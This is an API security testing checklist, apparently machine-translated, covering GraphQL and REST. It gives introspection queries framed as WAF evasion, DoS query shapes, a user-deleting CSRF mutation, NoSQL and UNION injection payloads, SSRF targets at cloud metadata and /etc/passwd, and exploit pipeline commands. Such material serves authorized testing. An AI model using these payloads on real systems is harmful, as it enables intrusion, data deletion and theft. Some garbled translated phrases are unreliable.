# Deep Testing of REST + GraphQL

## Complete GraphQL Security Test Checklist

### Introspection Probing (Level 3 Downgrade)
```graphql
# Level 1 — Standard
{ __schema { queryType { name } mutationType { name } types { name fields { name type { name } } } } }

# Level 2 — Streamlining of internal provinces (by bypassing) WAF）
{ __schema { types { name } } }

# Level 3 — Minimal detection
{ __type(name: "Query") { name } }
```
### DoS Attack Vectors
```graphql
# It's not a name.
query { a1: __typename a2: __typename ... a100: __typename }

# Batch Query Overload
[query1, query2, ..., query10]

# Loop Query
query { __schema { types { fields { type { fields { type { fields { name } } } } } } } }

# Command overload
query { __typename @skip(if: false) @include(if: true) ... }
```
### Authorization Test
```graphql
# GET Mutation（CSRF）
GET /graphql?query=mutation+{+deleteUser(id:1)+}

# Batch queries bypass authentication
[
  { "query": "query { me { id } }" },
  { "query": "mutation { deleteUser(id: 2) }" }
]
```
## REST API Deep Testing

### Method Manipulation Matrix

| Endpoint | GET | POST | PUT | PATCH | DELETE | OPTIONS |
|---|---|---|---|---|---|---|
| /users | Accessible | Test unauthorized creation | Test bulk overwrite | Test field injection | Test cascade deletion | Information leakage |
| /users/me | Baseline | — | Test privilege escalation | Test field append | Test self-deletion | — |

### Parameter Injection
```json
// NoSQL Injection
{"username": {"$gt": ""}, "password": {"$ne": ""}}

// Batch Values
{"email": "user@example.com", "role": "admin", "isAdmin": true}

// Parameter pollution
GET /api/users?role=user&role=admin

// JSON Cluster Injection
{"ids": [1, 2, 3]} → {"ids": ["1 UNION SELECT ..."]}
```

### SSRF via API

```
Common SSRF Parameters: webhook_url, callback_url, avatar_url, import_url, 
                redirect_uri, file_url, proxy_url, image_url
Test: http://169.254.169.254/latest/meta-data/ (AWS)
      http://metadata.google.internal/ (GCP)
      file:///etc/passwd
```
## Automation Toolchain

### Vespasian (Traffic-Driven Specification Generation)
```bash
# Climb from a no-head browser
vespasian crawl --url https://target.com --depth 3

# From Burp/HAR Import
vespasian import --file traffic.har

# Export OpenAPI 3.0 + GraphQL SDL
vespasian export --format openapi3 --output api-spec.yaml
```
### Entropy (LLM Attack Generation)
```bash
# Based on spec Autotest
entropy --spec api-spec.yaml --live --persona all

# Five parallel personalities.：
# - malicious_insider: IDOR/Batch Values/Permissions Up
# - bot_swarm: Speed-bound round./DoS/Automation abuse
# - penetration_tester: Injection/Authentication bypasses
# - impatient_consumer: Competition conditions/Error Handling
# - confused_user: Unexpected input/Border testing

# CI Mode
entropy --spec api-spec.yaml --ci --watch
```
### api.sh (8-stage pipeline)
```bash
# Phase 1-3: GraphQL Reconnaissance → Utilization → Demolition.
./api.sh graphql-recon https://target.com/graphql
./api.sh graphql-exploit https://target.com/graphql

# Phase 4: REST Abuse
./api.sh rest-abuse https://target.com/api

# Phase 5: WebSocket
./api.sh ws-test wss://target.com/ws

# Phase 6: SOAP/XXE
./api.sh soap-xxe https://target.com/soap

# Phase 7: Speed-bound round.
./api.sh rate-bypass https://target.com/api

# Phase 8: Schema Harvest
./api.sh schema-harvest https://target.com
```

Source: OWASP API Top 10, Praetorian Vespasian, Entropy, FireTail GraphQL
